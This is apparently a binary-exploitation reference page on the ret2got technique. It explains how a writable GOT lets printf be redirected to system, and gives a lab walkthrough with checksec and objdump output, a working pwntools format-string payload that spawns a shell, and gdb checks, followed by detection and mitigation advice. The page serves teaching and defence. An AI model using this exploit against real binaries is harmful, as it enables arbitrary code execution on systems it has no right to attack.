# ret2got

> Overwrite a GOT entry so a routine library call (e.g. `printf`) is silently redirected to an attacker-chosen function (e.g. `system`), turning the next call into arbitrary code execution.

## Mechanism

!!! note "Why it works"
    Dynamically linked binaries do not embed the address of `printf`;
    they call through a pointer in the **GOT (Global Offset Table)**. The
    PLT stub jumps to `*(puts@got)`, and lazy binding writes the resolved
    libc address into that cell on first use. Crucially, under **Partial
    RELRO** (the default), `.got.plt` is **writable** for the lifetime of
    the process.

    The invariant: **a function call is an indirect jump through a
    mutable pointer, and whoever controls that pointer controls the call
    target.** If an [arbitrary-write-primitive](arbitrary-write-primitive.md)
    — a format string, an out-of-bounds write, a heap overflow into a
    function-pointer table — can reach `func@got` and replace it with
    `&system`, then the program's *own* next `func(arg)` becomes
    `system(arg)`. No control-flow hijack of a return address is needed;
    the program calls the hijacked function for you.

    The redirection only yields a clean win when the **calling
    convention lines up**: replacing `printf(user_input)` with
    `system(user_input)` works because both take a single `char*`. Choose
    the victim symbol so its arguments at the call site already point at
    something useful (often a `"/bin/sh"`-controllable buffer).

## Walkthrough

!!! warning "Lab only"
    Use a binary you own. This needs a writable GOT
    (**Partial RELRO** or none) plus a write primitive — here a classic
    format-string bug.

**1. Confirm the GOT is writable and locate entries:**

```text
$ checksec --file=./vuln
RELRO:    Partial RELRO        <- .got.plt writable
PIE:      No PIE
$ objdump -R ./vuln | grep -E 'printf|system'
0804a010 R_386_JUMP_SLOT   printf@GLIBC_2.0     <- target GOT slot
```

**2. Pick the overwrite.** We aim `printf@got` at libc `system`. With a
format-string write primitive, pwntools builds the writes for us:

```python
from pwn import *

elf  = ELF('./vuln')
libc = elf.libc
p    = process('./vuln')

offset = 7                            # format-string arg index of our buffer

payload = fmtstr_payload(
    offset,
    {elf.got['printf']: libc.sym['system']},
)
p.sendline(payload)
```

**3. Trigger the hijacked call.** The next time the program runs
`printf(buf)`, it actually runs `system(buf)`:

```python
p.sendline(b'/bin/sh')                # printf(buf) -> system("/bin/sh")
p.interactive()                       # => shell
```

??? example "Manual verification of the overwrite in gdb"
    ```text
    (gdb) x/wx 0x804a010              # printf@got, before
    0x804a010:  0x08048406            # points into PLT (lazy-bind stub)
    ... send format-string payload ...
    (gdb) x/wx 0x804a010              # after
    0x804a010:  0xf7e10360            # now == &system
    (gdb) p system
    $1 = {<text variable>} 0xf7e10360 <system>
    ```
    The slot has been repointed; the program is now structurally calling
    `system` wherever it believes it calls `printf`.

!!! note "ROP-driven GOT overwrite"
    The write need not be a format string. A ROP chain can call
    `read@plt`/`gets@plt` to scribble `&system` over a GOT slot, then
    redirect execution to the PLT stub of the patched function — the
    "GOT overwrite ROP" variant. Either way the corrupted cell is a
    [got-plt-overwrite](got-plt-overwrite.md) of a
    [function-pointer-overwrite](function-pointer-overwrite.md) flavor.

## Detection

- The GOT is normally write-once-at-resolve; a post-resolution write to
  `.got.plt` is anomalous and observable with a watchpoint
  (`gdb> watch *0x804a010`).
- A resolved GOT entry that points *outside* the expected library, or to
  a different symbol than its relocation names, is a strong indicator.

## Mitigation

- **Full RELRO** resolves and then `mprotect`s the entire GOT read-only
  before `main`, so the slot cannot be overwritten at all — the standard
  fix. See [no-execute-data-execution-prevention](../mitigation/no-execute-data-execution-prevention.md)
  for the complementary NX defense.
- [FORTIFY_SOURCE](../mitigation/fortify-source.md) and `%n`-disabling
  hardening blunt the format-string write primitive specifically.
- Remove the underlying [arbitrary-write-primitive](arbitrary-write-primitive.md)
  (e.g. the [format-string-write](format-string-write.md) bug).

## References

- [ir0nstone — GOT/PLT and GOT overwrite](https://ir0nstone.gitbook.io/notes/)
- [pwntools docs — fmtstr_payload](https://docs.pwntools.com/en/stable/fmtstr.html)
